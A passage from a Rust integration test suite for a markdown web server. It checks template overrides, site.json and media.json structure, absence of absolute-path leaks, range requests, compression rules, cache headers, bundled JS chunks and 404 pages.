    std::fs::create_dir_all(&template_dir).unwrap();

    let server = TestServerWithTemplates::start(&repo, Some(template_dir)).await;

    // Request a file that's NOT in the template folder - should fall back to compiled default
    let response = server.get("/.mbr/pico.min.css").await;

    assert_eq!(response.status(), 200);
    let body = response.text().await.unwrap();
    // pico.min.css is a compiled-in default, should be served
    assert!(
        !body.is_empty(),
        "Should fall back to compiled default for missing files"
    );
}

#[tokio::test]
async fn test_template_folder_overrides_html_templates() {
    let repo = TestRepo::new();
    repo.create_markdown("test.md", "# Test Page");

    // Create a custom template folder with custom HTML
    let template_dir = repo.path().join("custom-templates");
    std::fs::create_dir_all(&template_dir).unwrap();
    std::fs::write(
        template_dir.join("index.html"),
        r#"<!DOCTYPE html>
<html>
<head><title>Custom Template</title></head>
<body>
<div class="custom-wrapper">{{ markdown | safe }}</div>
</body>
</html>"#,
    )
    .unwrap();

    let server = TestServerWithTemplates::start(&repo, Some(template_dir)).await;
    let html = server.get_text("/test/").await;

    assert!(
        html.contains("Custom Template"),
        "Should use custom HTML template"
    );
    assert!(
        html.contains("custom-wrapper"),
        "Should render with custom wrapper"
    );
    assert!(
        html.contains("<h1 data-mbr-line=\"1\" id=\"test-page\">Test Page</h1>"),
        "Should still render markdown content"
    );
}

// ============================================================================
// Server Mode Configuration Tests
// ============================================================================

#[tokio::test]
async fn test_server_mode_sets_server_mode_true() {
    let repo = TestRepo::new();
    repo.create_markdown("test.md", "# Test");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/test/").await;

    // Server mode should have serverMode: true
    assert!(
        html.contains("\"serverMode\": true"),
        "Expected serverMode: true in server mode. Got: {}",
        &html[..std::cmp::min(2000, html.len())]
    );
    assert!(
        !html.contains("\"serverMode\": false"),
        "Should not have serverMode: false in server mode"
    );
}

#[tokio::test]
async fn test_server_mode_includes_components() {
    let repo = TestRepo::new();
    repo.create_markdown("test.md", "# Test");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/test/").await;

    // Should include the components script
    assert!(
        html.contains("mbr-components.min.js"),
        "Expected mbr-components.min.js script reference in HTML"
    );
}

#[tokio::test]
async fn test_site_json_returns_valid_structure() {
    let repo = TestRepo::new();
    repo.create_markdown("one.md", "# One");
    repo.create_markdown("two.md", "# Two");

    let server = TestServer::start(&repo).await;
    let response = server.get("/.mbr/site.json").await;

    assert_eq!(response.status(), 200);

    let body: serde_json::Value = response.json().await.unwrap();

    // Should have markdown_files array
    assert!(
        body["markdown_files"].is_array(),
        "Expected markdown_files array in site.json"
    );

    let files = body["markdown_files"].as_array().unwrap();
    assert!(
        files.len() >= 2,
        "Expected at least 2 files in markdown_files"
    );

    // Each file should have required fields
    for file in files {
        assert!(file["url_path"].is_string(), "Expected url_path in file");
        assert!(file["raw_path"].is_string(), "Expected raw_path in file");
        assert!(
            file["created"].is_number(),
            "Expected created timestamp in file"
        );
        assert!(
            file["modified"].is_number(),
            "Expected modified timestamp in file"
        );
    }
}

/// `raw_path` is a public customization API (`file.raw_path.split('/').pop()`),
/// so it must be repo-relative and `/`-separated on every platform, and must
/// never leak the host's absolute directory layout into a published site.
#[tokio::test]
async fn test_site_json_raw_path_is_relative_and_slash_separated() {
    let repo = TestRepo::new();
    repo.create_markdown("top.md", "# Top");
    repo.create_markdown("docs/guide.md", "# Guide");
    repo.create_markdown("docs/deep/nested/page.md", "# Nested");
    repo.create_markdown("docs/index.md", "# Docs Index");

    let server = TestServer::start(&repo).await;
    let body: serde_json::Value = server.get("/.mbr/site.json").await.json().await.unwrap();

    // The absolute root, in the form it would appear if it leaked.
    let root_str = repo.path().to_string_lossy().to_string();

    let raw_paths: Vec<String> = body["markdown_files"]
        .as_array()
        .expect("markdown_files array")
        .iter()
        .map(|f| {
            f["raw_path"]
                .as_str()
                .expect("raw_path should be a string")
                .to_string()
        })
        .collect();

    assert!(!raw_paths.is_empty(), "expected markdown files");

    for raw in &raw_paths {
        assert!(
            !raw.contains('\\'),
            "raw_path must be `/`-separated, got {raw}"
        );
        assert!(
            !raw.contains(&root_str),
            "raw_path must not leak the absolute root {root_str}, got {raw}"
        );
        // Relative, and (for this fixture, whose files all live under the root)
        // without upward traversal.
        assert!(
            !raw.starts_with('/') && !raw.starts_with(".."),
            "raw_path must be repo-relative, got {raw}"
        );
        // Windows absolute paths start with a drive letter rather than `/`.
        assert!(
            !raw.contains(':'),
            "raw_path must not contain a drive prefix, got {raw}"
        );
    }

    let mut sorted = raw_paths.clone();
    sorted.sort();
    assert_eq!(
        sorted,
        vec![
            "docs/deep/nested/page.md".to_string(),
            "docs/guide.md".to_string(),
            "docs/index.md".to_string(),
            "top.md".to_string(),
        ],
        "raw_path values should be exactly the repo-relative source paths"
    );

    // The documented customization idiom must still recover the file name.
    let names: Vec<&str> = raw_paths
        .iter()
        .map(|p| p.rsplit('/').next().unwrap())
        .collect();
    assert!(
        names.contains(&"index.md"),
        "index detection must still work"
    );
}

/// Creates a repo containing one of every payload-reachable file kind, so a
/// whole-document leak scan actually exercises the `other_files` /
/// `StaticFileMetadata` surface rather than only `markdown_files`.
///
/// An earlier version of the leak test used a markdown-only fixture, which left
/// `other_files` empty and missed an absolute path in `metadata.path`.
fn repo_with_all_file_kinds() -> TestRepo {
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note");
    repo.create_markdown("docs/guide.md", "# Guide");
    repo.create_markdown("docs/index.md", "# Docs");
    repo.create_static_file("images/pic.png", b"\x89PNG\r\n\x1a\nfake");
    repo.create_static_file("images/nested/deep.jpg", b"\xff\xd8\xfffake");
    repo.create_static_file("docs/report.pdf", b"%PDF-1.4 fake");
    repo.create_static_file("videos/clip.mp4", b"\x00\x00\x00\x18ftypmp42");
    repo.create_static_file("audio/sound.mp3", b"ID3fake");
    repo.create_static_file("data/notes.txt", b"some searchable text");
    repo.create_static_file("data/blob.bin", b"\x00\x01\x02");
    repo
}

/// Asserts no value anywhere in `json` contains the repo's absolute root.
///
/// Walks the parsed document rather than substring-scanning the raw text so a
/// failure names the exact JSON path, and checks both the plain and
/// JSON-escaped forms (a Windows path is embedded with doubled backslashes).
fn assert_no_absolute_paths(label: &str, body: &str, root: &std::path::Path) {
    let root_str = root.to_string_lossy().to_string();
    let escaped = root_str.replace('\\', "\\\\");

    let parsed: serde_json::Value =
        serde_json::from_str(body).unwrap_or_else(|e| panic!("{label} should be valid JSON: {e}"));

    fn walk(node: &serde_json::Value, path: &str, needle: &str, hits: &mut Vec<String>) {
        match node {
            serde_json::Value::Object(map) => {
                for (k, v) in map {
                    walk(v, &format!("{path}.{k}"), needle, hits);
                }
            }
            serde_json::Value::Array(items) => {
                for (i, v) in items.iter().enumerate() {
                    walk(v, &format!("{path}[{i}]"), needle, hits);
                }
            }
            serde_json::Value::String(s) if s.contains(needle) => {
                hits.push(format!("{path} = {s}"));
            }
            _ => {}
        }
    }

    let mut hits = Vec::new();
    walk(&parsed, "", &root_str, &mut hits);
    assert!(
        hits.is_empty(),
        "{label} leaked the absolute repo root at:\n  {}",
        hits.join("\n  ")
    );

    assert!(
        !body.contains(&escaped),
        "{label} leaked the escaped absolute repo root {escaped}"
    );
}

/// No absolute host path may appear anywhere in `site.json`. Guards the whole
/// document, including the `other_files` / `StaticFileMetadata` surface.
#[tokio::test]
async fn test_site_json_contains_no_absolute_host_paths() {
    let repo = repo_with_all_file_kinds();
    let server = TestServer::start(&repo).await;
    let body = server.get("/.mbr/site.json").await.text().await.unwrap();

    assert_no_absolute_paths("site.json", &body, repo.path());
}

/// Same guarantee for `media.json`, which is where server mode serves
/// `other_files` (site.json strips them). This is the payload that actually
/// carries `StaticFileMetadata`, so without this test the struct is unchecked.
#[tokio::test]
async fn test_media_json_contains_no_absolute_host_paths() {
    let repo = repo_with_all_file_kinds();
    let server = TestServer::start(&repo).await;
    let body = server.populated_media_text().await;

    let parsed: serde_json::Value = serde_json::from_str(&body).expect("valid JSON");
    let other = parsed["other_files"]
        .as_array()
        .expect("media.json should expose other_files");
    assert!(
        !other.is_empty(),
        "fixture must actually produce other_files, otherwise this test proves nothing"
    );

    assert_no_absolute_paths("media.json", &body, repo.path());
}

/// Prev/next sibling navigation is computed by matching each file's parent
/// directory against the current page's. Both sides must use the same
/// representation; when `raw_path` was absolute and the current page's parent
/// was repo-relative they never matched and the links silently vanished.
#[tokio::test]
async fn test_sibling_navigation_links_are_populated() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/a.md", "# Alpha");
    repo.create_markdown("docs/b.md", "# Bravo");
    repo.create_markdown("docs/c.md", "# Charlie");
    // A file in a different folder must not appear as a sibling.
    repo.create_markdown("other/z.md", "# Zulu");

    let server = TestServer::start(&repo).await;
    let html = server.get("/docs/b/").await.text().await.unwrap();

    assert!(
        html.contains("prevPage") || html.contains("nextPage"),
        "expected sibling navigation to be emitted for a page with siblings"
    );
    assert!(
        html.contains("/docs/a/") && html.contains("/docs/c/"),
        "expected both siblings to be linked, got:\n{html}"
    );
    assert!(
        !html.contains("/other/z/"),
        "a file in another folder must not be treated as a sibling"
    );
}

#[tokio::test]
async fn test_site_json_includes_frontmatter() {
    let repo = TestRepo::new();
    let mut frontmatter = std::collections::HashMap::new();
    frontmatter.insert("title", "My Title");
    frontmatter.insert("tags", "rust, web");
    repo.create_markdown_with_frontmatter("tagged.md", &frontmatter, "Content here.");

    let server = TestServer::start(&repo).await;
    let body: serde_json::Value = server.get("/.mbr/site.json").await.json().await.unwrap();

    let files = body["markdown_files"].as_array().unwrap();
    let tagged_file = files
        .iter()
        .find(|f| f["url_path"].as_str().unwrap().contains("tagged"));

    assert!(
        tagged_file.is_some(),
        "Expected to find tagged.md in site.json"
    );

    let tagged = tagged_file.unwrap();
    assert!(
        tagged["frontmatter"].is_object(),
        "Expected frontmatter object"
    );
    assert_eq!(tagged["frontmatter"]["title"].as_str(), Some("My Title"));
}

#[tokio::test]
async fn test_site_json_other_files_kind_structure() {
    // Test T013: Verify other_files include metadata.kind with type structure
    // Note: other_files are served via /.mbr/media.json (not site.json) in server mode
    let repo = TestRepo::new();

    // Create a video file (will be classified as video type)
    repo.create_dir("videos");
    repo.create_static_file("videos/demo.mp4", b"fake video data");

    // Create an image file
    repo.create_dir("images");
    repo.create_static_file("images/photo.jpg", b"fake jpg data");

    // Create a PDF file
    repo.create_static_file("document.pdf", b"%PDF-1.4 fake pdf");

    let server = TestServer::start(&repo).await;

    // Verify site.json no longer contains other_files in server mode
    let site_body: serde_json::Value = server.get("/.mbr/site.json").await.json().await.unwrap();
    assert!(
        site_body["other_files"].is_null(),
        "site.json should NOT contain other_files in server mode"
    );

    // Fetch media.json which has other_files
    let body: serde_json::Value = server.populated_media_json().await;

    // Should have other_files array
    assert!(
        body["other_files"].is_array(),
        "Expected other_files array in media.json"
    );

    let other_files = body["other_files"].as_array().unwrap();
    assert!(
        !other_files.is_empty(),
        "Expected at least one file in other_files"
    );

    // Find the video file
    let video_file = other_files
        .iter()
        .find(|f| f["url_path"].as_str().unwrap_or("").contains("demo.mp4"));

    assert!(
        video_file.is_some(),
        "Expected to find demo.mp4 in other_files"
    );

    let video = video_file.unwrap();
    // Verify the metadata.kind structure has a "type" field
    assert!(
        video["metadata"]["kind"]["type"].is_string(),
        "Expected metadata.kind.type to be a string in video file"
    );
    assert_eq!(
        video["metadata"]["kind"]["type"].as_str(),
        Some("video"),
        "Expected video file to have kind.type = 'video'"
    );

    // Find the image file
    let image_file = other_files
        .iter()
        .find(|f| f["url_path"].as_str().unwrap_or("").contains("photo.jpg"));

    assert!(
        image_file.is_some(),
        "Expected to find photo.jpg in other_files"
    );

    let image = image_file.unwrap();
    assert_eq!(
        image["metadata"]["kind"]["type"].as_str(),
        Some("image"),
        "Expected image file to have kind.type = 'image'"
    );

    // Find the PDF file
    let pdf_file = other_files.iter().find(|f| {
        f["url_path"]
            .as_str()
            .unwrap_or("")
            .contains("document.pdf")
    });

    assert!(
        pdf_file.is_some(),
        "Expected to find document.pdf in other_files"
    );

    let pdf = pdf_file.unwrap();
    assert_eq!(
        pdf["metadata"]["kind"]["type"].as_str(),
        Some("pdf"),
        "Expected PDF file to have kind.type = 'pdf'"
    );
}

#[tokio::test]
async fn test_site_json_srt_file_classified_as_text() {
    // Test T014: Verify .srt files are classified as text type
    // Note: other_files are served via /.mbr/media.json (not site.json) in server mode
    let repo = TestRepo::new();

    // Create an .srt subtitle file
    repo.create_dir("subtitles");
    repo.create_static_file(
        "subtitles/movie.srt",
        b"1\n00:00:01,000 --> 00:00:04,000\nSubtitle text here",
    );

    // Also create a .vtt file to verify other text types
    repo.create_static_file(
        "subtitles/movie.vtt",
        b"WEBVTT\n\n00:00:01.000 --> 00:00:04.000\nSubtitle text here",
    );

    let server = TestServer::start(&repo).await;
    let body: serde_json::Value = server.populated_media_json().await;

    let other_files = body["other_files"].as_array().unwrap();

    // Find the .srt file
    let srt_file = other_files
        .iter()
        .find(|f| f["url_path"].as_str().unwrap_or("").contains("movie.srt"));

    assert!(
        srt_file.is_some(),
        "Expected to find movie.srt in other_files"
    );

    let srt = srt_file.unwrap();
    assert!(
        srt["metadata"]["kind"]["type"].is_string(),
        "Expected metadata.kind.type to be a string in srt file"
    );
    assert_eq!(
        srt["metadata"]["kind"]["type"].as_str(),
        Some("text"),
        "Expected .srt file to have kind.type = 'text'"
    );

    // Verify .vtt is also classified as text
    let vtt_file = other_files
        .iter()
        .find(|f| f["url_path"].as_str().unwrap_or("").contains("movie.vtt"));

    assert!(
        vtt_file.is_some(),
        "Expected to find movie.vtt in other_files"
    );

    let vtt = vtt_file.unwrap();
    assert_eq!(
        vtt["metadata"]["kind"]["type"].as_str(),
        Some("text"),
        "Expected .vtt file to have kind.type = 'text'"
    );
}

// ============================================================================
// HTTP Range Request Tests
// ============================================================================

#[tokio::test]
async fn test_range_request_partial_content() {
    let repo = TestRepo::new();
    // Create a file with known content for byte-level verification
    let content = b"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ";
    repo.create_static_file("video.bin", content);

    let server = TestServer::start(&repo).await;

    // Request bytes 10-19 (inclusive)
    let response = server
        .client
        .get(server.url("/video.bin"))
        .header("Range", "bytes=10-19")
        .send()
        .await
        .expect("Request failed");

    // Should return 206 Partial Content
    assert_eq!(
        response.status(),
        206,
        "Expected 206 Partial Content for range request"
    );

    // Should have Content-Range header
    let content_range = response
        .headers()
        .get("content-range")
        .expect("Expected Content-Range header");
    assert!(
        content_range.to_str().unwrap().contains("bytes 10-19/36"),
        "Content-Range should indicate bytes 10-19 of 36. Got: {:?}",
        content_range
    );

    // Should return exactly the requested bytes
    let body = response.bytes().await.unwrap();
    assert_eq!(body.as_ref(), b"ABCDEFGHIJ", "Body should be bytes 10-19");
}

#[tokio::test]
async fn test_range_request_suffix() {
    let repo = TestRepo::new();
    let content = b"0123456789ABCDEFGHIJ";
    repo.create_static_file("data.bin", content);

    let server = TestServer::start(&repo).await;

    // Request last 5 bytes
    let response = server
        .client
        .get(server.url("/data.bin"))
        .header("Range", "bytes=-5")
        .send()
        .await
        .expect("Request failed");

    assert_eq!(response.status(), 206);

    let body = response.bytes().await.unwrap();
    assert_eq!(body.as_ref(), b"FGHIJ", "Should return last 5 bytes");
}

#[tokio::test]
async fn test_range_request_from_offset() {
    let repo = TestRepo::new();
    let content = b"0123456789ABCDEFGHIJ";
    repo.create_static_file("data.bin", content);

    let server = TestServer::start(&repo).await;

    // Request from byte 15 to end
    let response = server
        .client
        .get(server.url("/data.bin"))
        .header("Range", "bytes=15-")
        .send()
        .await
        .expect("Request failed");

    assert_eq!(response.status(), 206);

    let body = response.bytes().await.unwrap();
    assert_eq!(body.as_ref(), b"FGHIJ", "Should return bytes 15 to end");
}

#[tokio::test]
async fn test_range_request_accept_ranges_header() {
    let repo = TestRepo::new();
    repo.create_static_file("file.bin", b"content");

    let server = TestServer::start(&repo).await;

    // Regular request (no Range header) should advertise Accept-Ranges
    let response = server.get("/file.bin").await;

    assert_eq!(response.status(), 200);

    let accept_ranges = response.headers().get("accept-ranges");
    assert!(
        accept_ranges.is_some(),
        "Expected Accept-Ranges header to advertise range support"
    );
    assert_eq!(
        accept_ranges.unwrap().to_str().unwrap(),
        "bytes",
        "Accept-Ranges should be 'bytes'"
    );
}

/// Regression: `CompressionLayer::new()`'s default predicate only excludes
/// gRPC, images and SSE, so a plain `GET` of an `.mp4` with
/// `Accept-Encoding: gzip` used to come back `content-encoding: gzip` +
/// `transfer-encoding: chunked` with **no** `content-length` and **no**
/// `accept-ranges` (tower-http strips both when it compresses). That destroys
/// seeking and duration detection in any client that negotiates gzip — and
/// burns CPU gzipping already-compressed H.264.
#[tokio::test]
async fn test_video_is_never_gzipped() {
    let repo = TestRepo::new();
    // Well above the 32-byte SizeAbove floor so compression is genuinely on
    // the table for this response.
    repo.create_static_file("clip.mp4", &vec![b'A'; 64 * 1024]);

    let server = TestServer::start(&repo).await;

    let response = server
        .client
        .get(server.url("/clip.mp4"))
        .header("Accept-Encoding", "gzip")
        .send()
        .await
        .expect("Request failed");

    assert_eq!(response.status(), 200);
    assert_eq!(
        response.headers().get("content-encoding"),
        None,
        "video must not be gzipped, got headers: {:?}",
        response.headers()
    );
    assert_eq!(
        response
            .headers()
            .get("accept-ranges")
            .and_then(|v| v.to_str().ok()),
        Some("bytes"),
        "compression strips accept-ranges, which breaks seeking"
    );
    assert_eq!(
        response
            .headers()
            .get("content-length")
            .and_then(|v| v.to_str().ok()),
        Some("65536"),
        "compression strips content-length, which breaks duration detection"
    );

    let body = response.bytes().await.unwrap();
    assert_eq!(
        body.len(),
        64 * 1024,
        "body must be the raw, unmodified file"
    );
}

/// The exclusion must be narrow: HTML still gets compressed.
#[tokio::test]
async fn test_html_is_still_gzipped() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "page.md",
        &format!("# Page\n\n{}", "lorem ipsum ".repeat(500)),
    );

    let server = TestServer::start(&repo).await;

    let response = server
        .client
        .get(server.url("/page/"))
        .header("Accept-Encoding", "gzip")
        .send()
        .await
        .expect("Request failed");

    assert_eq!(response.status(), 200);
    assert_eq!(
        response
            .headers()
            .get("content-encoding")
            .and_then(|v| v.to_str().ok()),
        Some("gzip"),
        "markdown pages should still be compressed, got headers: {:?}",
        response.headers()
    );
}

#[tokio::test]
async fn test_range_request_invalid_range() {
    let repo = TestRepo::new();
    repo.create_static_file("small.bin", b"tiny");

    let server = TestServer::start(&repo).await;

    // Request beyond file size
    let response = server
        .client
        .get(server.url("/small.bin"))
        .header("Range", "bytes=100-200")
        .send()
        .await
        .expect("Request failed");

    // Should return 416 Range Not Satisfiable
    assert_eq!(
        response.status(),
        416,
        "Expected 416 Range Not Satisfiable for invalid range"
    );
}

// ============================================================================
// Cache Headers Tests
// ============================================================================

#[tokio::test]
async fn test_cache_headers_on_markdown() {
    let repo = TestRepo::new();
    repo.create_markdown("page.md", "# Test Page");

    let server = TestServer::start(&repo).await;
    let response = server.get("/page/").await;

    assert_eq!(response.status(), 200);

    // Check Cache-Control header
    let cache_control = response.headers().get("cache-control");
    assert!(
        cache_control.is_some(),
        "Markdown pages should have Cache-Control header"
    );
    assert_eq!(cache_control.unwrap().to_str().unwrap(), "no-cache");

    // Check ETag header
    let etag = response.headers().get("etag");
    assert!(etag.is_some(), "Markdown pages should have ETag header");
    let etag_value = etag.unwrap().to_str().unwrap();
    assert!(
        etag_value.starts_with("W/\""),
        "ETag should be weak (W/\"...\")"
    );

    // Check Last-Modified header
    let last_modified = response.headers().get("last-modified");
    assert!(
        last_modified.is_some(),
        "Markdown pages should have Last-Modified header"
    );
}

#[tokio::test]
async fn test_cache_headers_on_default_assets() {
    let repo = TestRepo::new();

    let server = TestServer::start(&repo).await;
    let response = server.get("/.mbr/theme.css").await;

    assert_eq!(response.status(), 200);

    // Check Cache-Control header
    let cache_control = response.headers().get("cache-control");
    assert!(
        cache_control.is_some(),
        "Default assets should have Cache-Control header"
    );
    assert_eq!(cache_control.unwrap().to_str().unwrap(), "no-cache");

    // Check ETag header
    let etag = response.headers().get("etag");
    assert!(etag.is_some(), "Default assets should have ETag header");
}

#[tokio::test]
async fn test_cache_headers_on_static_files() {
    let repo = TestRepo::new();
    repo.create_static_file("test.txt", b"Static file content");

    let server = TestServer::start(&repo).await;
    let response = server.get("/test.txt").await;

    assert_eq!(response.status(), 200);

    // Check Cache-Control header
    let cache_control = response.headers().get("cache-control");
    assert!(
        cache_control.is_some(),
        "Static files should have Cache-Control header"
    );
    assert_eq!(cache_control.unwrap().to_str().unwrap(), "no-cache");
}

#[tokio::test]
async fn test_cache_headers_on_directory_listing() {
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_markdown("docs/one.md", "# One");
    repo.create_markdown("docs/two.md", "# Two");

    let server = TestServer::start(&repo).await;
    let response = server.get("/docs/").await;

    assert_eq!(response.status(), 200);

    // Directory listings should use no-store since they're truly dynamic
    let cache_control = response.headers().get("cache-control");
    assert!(
        cache_control.is_some(),
        "Directory listings should have Cache-Control header"
    );
    assert_eq!(cache_control.unwrap().to_str().unwrap(), "no-store");

    // Should still have ETag
    let etag = response.headers().get("etag");
    assert!(etag.is_some(), "Directory listings should have ETag header");
}

#[tokio::test]
async fn test_etag_changes_with_content() {
    let repo = TestRepo::new();
    repo.create_markdown("mutable.md", "# Original Content");

    let server = TestServer::start(&repo).await;

    // Get first ETag
    let response1 = server.get("/mutable/").await;
    let etag1 = response1
        .headers()
        .get("etag")
        .unwrap()
        .to_str()
        .unwrap()
        .to_string();

    // Modify the file
    std::fs::write(repo.path().join("mutable.md"), "# Modified Content").unwrap();

    // Small delay to ensure file is written
    tokio::time::sleep(Duration::from_millis(50)).await;

    // Get second ETag - should be different
    let response2 = server.get("/mutable/").await;
    let etag2 = response2
        .headers()
        .get("etag")
        .unwrap()
        .to_str()
        .unwrap()
        .to_string();

    assert_ne!(etag1, etag2, "ETag should change when content changes");
}

// ==================== Video Enhancement Tests ====================

#[tokio::test]
async fn test_components_js_bundle_served() {
    let repo = TestRepo::new();

    let server = TestServer::start(&repo).await;
    let response = server.get("/.mbr/components/mbr-components.min.js").await;

    assert_eq!(
        response.status(),
        200,
        "Components JS bundle should be served at /.mbr/components/mbr-components.min.js"
    );

    let content_type = response.headers().get("content-type").unwrap();
    assert!(
        content_type.to_str().unwrap().contains("javascript"),
        "Should have javascript content type"
    );
}

#[tokio::test]
async fn test_graph_chunks_served() {
    // The lazy-loaded mini-graph, genealogy, task-panel, review, search-extras
    // and flashcard chunks are compiled into the binary (DEFAULT_FILES) and must
    // be served alongside the main bundle.
    let repo = TestRepo::new();

    let server = TestServer::start(&repo).await;

    for path in [
        "/.mbr/components/mbr-graph.min.js",
        "/.mbr/components/mbr-genealogy.min.js",
        "/.mbr/components/mbr-tasks.min.js",
        "/.mbr/components/mbr-review.min.js",
        "/.mbr/components/mbr-search-extras.min.js",
        "/.mbr/components/mbr-flashcards.min.js",
        "/.mbr/components/mbr-flashcards-reading.min.js",
        "/.mbr/components/mbr-not-found.min.js",
    ] {
        let response = server.get(path).await;
        assert_eq!(response.status(), 200, "Chunk should be served at {path}");

        let content_type = response.headers().get("content-type").unwrap();
        assert!(
            content_type.to_str().unwrap().contains("javascript"),
            "{path} should have javascript content type"
        );
    }
}

#[tokio::test]
async fn test_markdown_field_bundle_served() {
    // `<mbr-markdown-field>` is loaded by host apps, not by mbr's pages, at
    // this exact URL (docs/customization/markdown-field.md): a self-defining
    // ES module served as JavaScript.
    let repo = TestRepo::new();
    let server = TestServer::start(&repo).await;

    let path = "/.mbr/components/mbr-markdown-field.min.js";
    let response = server.get(path).await;
    assert_eq!(response.status(), 200, "{path} should be served");
    let content_type = response.headers().get("content-type").unwrap();
    assert!(
        content_type.to_str().unwrap().contains("javascript"),
        "{path} should have javascript content type"
    );
    let body = response.text().await.unwrap();
    assert!(
        body.contains("mbr-markdown-field"),
        "{path} should define <mbr-markdown-field>"
    );

    // No mbr page loads it: the main bundle never names it.
    let main = server
        .get_text("/.mbr/components/mbr-components.min.js")
        .await;
    assert!(!main.contains("mbr-markdown-field"));
}

#[tokio::test]
async fn test_components_js_bundle_no_missing_imports() {
    // This test verifies that the JS bundle doesn't try to dynamically import
    // files that aren't served, which would cause 404 errors in the browser.
    let repo = TestRepo::new();

    let server = TestServer::start(&repo).await;
    let js_content = server
        .get_text("/.mbr/components/mbr-components.min.js")
        .await;

    // Relative dynamic imports (e.g. import("./main-abc123.js")) indicate
    // unintended vite code splitting into hashed chunks that are never served.
    assert!(
        !js_content.contains(r#"import("./"#) && !js_content.contains(r#"import('./"#),
        "Components bundle contains relative dynamic imports (unintended code \
         splitting). Check vite.config.ts inlineDynamicImports."
    );

    // The `<mbr-editor>` trigger intentionally lazy-loads the heavy Crepe editor
    // chunk via a runtime dynamic import. That chunk is explicitly served (see
    // DEFAULT_FILES in assets.rs), so it is allowed — but any OTHER absolute
    // `/.mbr/components/` chunk import would be an unserved code-split artifact.
    const EDITOR_CHUNK: &str = "/.mbr/components/mbr-editor.min.js";
    let stripped = js_content
        .replace(&format!(r#"import("{EDITOR_CHUNK}")"#), "")
        .replace(&format!(r#"import('{EDITOR_CHUNK}')"#), "");
    assert!(
        !stripped.contains(r#"import("/.mbr/components/"#)
            && !stripped.contains(r#"import('/.mbr/components/"#),
        "Components bundle imports an unexpected /.mbr/components/ chunk that may \
         not be served."
    );

    // If the editor chunk is referenced, confirm it is actually served.
    if js_content.contains(EDITOR_CHUNK) {
        let resp = server.get(EDITOR_CHUNK).await;
        assert_eq!(
            resp.status(),
            200,
            "The lazy-loaded editor chunk must be served at {EDITOR_CHUNK}"
        );
    }

    // The mini-graph, genealogy, task-panel, review and flashcard chunks are lazy-loaded
    // through runtime-computed URLs (asset base + "components/<chunk>.min.js"),
    // so they never appear as literal import() targets — which is also why the
    // absolute-import assertion above needs no exemption for them. If the
    // bundle references any of those chunk filenames, that chunk must actually
    // be served.
    for chunk in [
        "mbr-graph.min.js",
        "mbr-genealogy.min.js",
        "mbr-tasks.min.js",
        "mbr-review.min.js",
        "mbr-search-extras.min.js",
        "mbr-flashcards.min.js",
        "mbr-flashcards-reading.min.js",
        "mbr-not-found.min.js",
    ] {
        if js_content.contains(chunk) {
            let path = format!("/.mbr/components/{chunk}");
            let resp = server.get(&path).await;
            assert_eq!(
                resp.status(),
                200,
                "The lazy-loaded chunk referenced by the bundle must be served at {path}"
            );
        }
    }
}

#[tokio::test]
async fn test_video_in_markdown_gets_video_tag() {
    let repo = TestRepo::new();
    // Use image syntax to embed a video (which gets converted to <video> tag)
    repo.create_markdown(
        "video-page.md",
        "# Video Page\n\n![My Video](test.mp4)\n\nSome text after.",
    );

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/video-page/").await;

    // The markdown should render a <video> element
    assert!(
        html.contains("<video"),
        "Page with video should have <video> element. Got: {}",
        html
    );
}

// ============================================================================
// Error page tests
// ============================================================================

#[tokio::test]
async fn test_404_returns_error_page_html() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello World");

    let server = TestServer::start(&repo).await;
    let response = server.get("/non-existent-page/").await;

    // Should return 404 status
    assert_eq!(response.status(), 404);

    let html = response.text().await.expect("Failed to get response text");

    // Should contain error page structure
    assert!(
        html.contains("<h1>404</h1>"),
        "Error page should display 404 code"
    );
    assert!(
        html.contains("Not Found"),
        "Error page should display 'Not Found' title"
    );
}

#[tokio::test]
async fn test_404_error_page_shows_requested_url() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello World");

    let server = TestServer::start(&repo).await;
    let html = server
        .get_text("/some/deep/path/that/does/not/exist/")
        .await;

    // Error page should show the requested URL
    // Check for unique path segments that will be present regardless of encoding
    assert!(
        html.contains("some")
            && html.contains("deep")
            && html.contains("path")
            && html.contains("exist"),
        "Error page should show the requested URL. Got: {}",
        html
    );
}

#[tokio::test]
async fn test_404_error_page_includes_navigation() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello World");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/missing-page/").await;

    // Error page should have navigation elements
    assert!(
        html.contains("Go Back") || html.contains("history.back"),
        "Error page should have a back button"
    );
    assert!(
        html.contains("Home") || html.contains("href=\"/\""),
        "Error page should have a home link"
    );
    assert!(
        html.contains("mbr-search") || html.contains("search"),
        "Error page should suggest using search"
    );
}

/// The 404 page carries the element that suggests where a missing page went
/// (matched in the browser from site.json), and the chunk it loads is served.
#[tokio::test]
async fn test_404_error_page_carries_not_found_suggestions() {
    let repo = TestRepo::new();
    repo.create_markdown("archive/moved.md", "# Moved");

    let server = TestServer::start(&repo).await;
    let response = server.get("/notes/moved/").await;
    assert_eq!(response.status(), 404);
    let html = response.text().await.unwrap();
    assert!(
        html.contains("<mbr-not-found-suggestions"),
        "404 page should carry the suggestions element"
    );

    let chunk = server.get("/.mbr/components/mbr-not-found.min.js").await;
    assert_eq!(chunk.status(), 200);
}

#[tokio::test]
async fn test_404_error_page_has_proper_content_type() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello World");

    let server = TestServer::start(&repo).await;
    let response = server.get("/non-existent/").await;

    // Should return HTML content type
    let content_type = response
        .headers()
        .get("content-type")
        .map(|v| v.to_str().unwrap_or(""));
    assert!(
        content_type.is_some_and(|ct| ct.contains("text/html")),
        "Error page should have text/html content type. Got: {:?}",
        content_type
    );
}

// ============================================================================
// Theme Configuration Tests
// ============================================================================

/// Helper to start a server with a specific theme
struct TestServerWithTheme {
    port: u16,
    client: reqwest::Client,
    _handle: tokio::task::JoinHandle<()>,
}

impl TestServerWithTheme {
    async fn start(repo: &TestRepo, theme: &str) -> Self {
        let port = find_available_port();
        let root_dir = repo.path().to_path_buf();
        let theme = theme.to_string();

        let handle = tokio::spawn(async move {
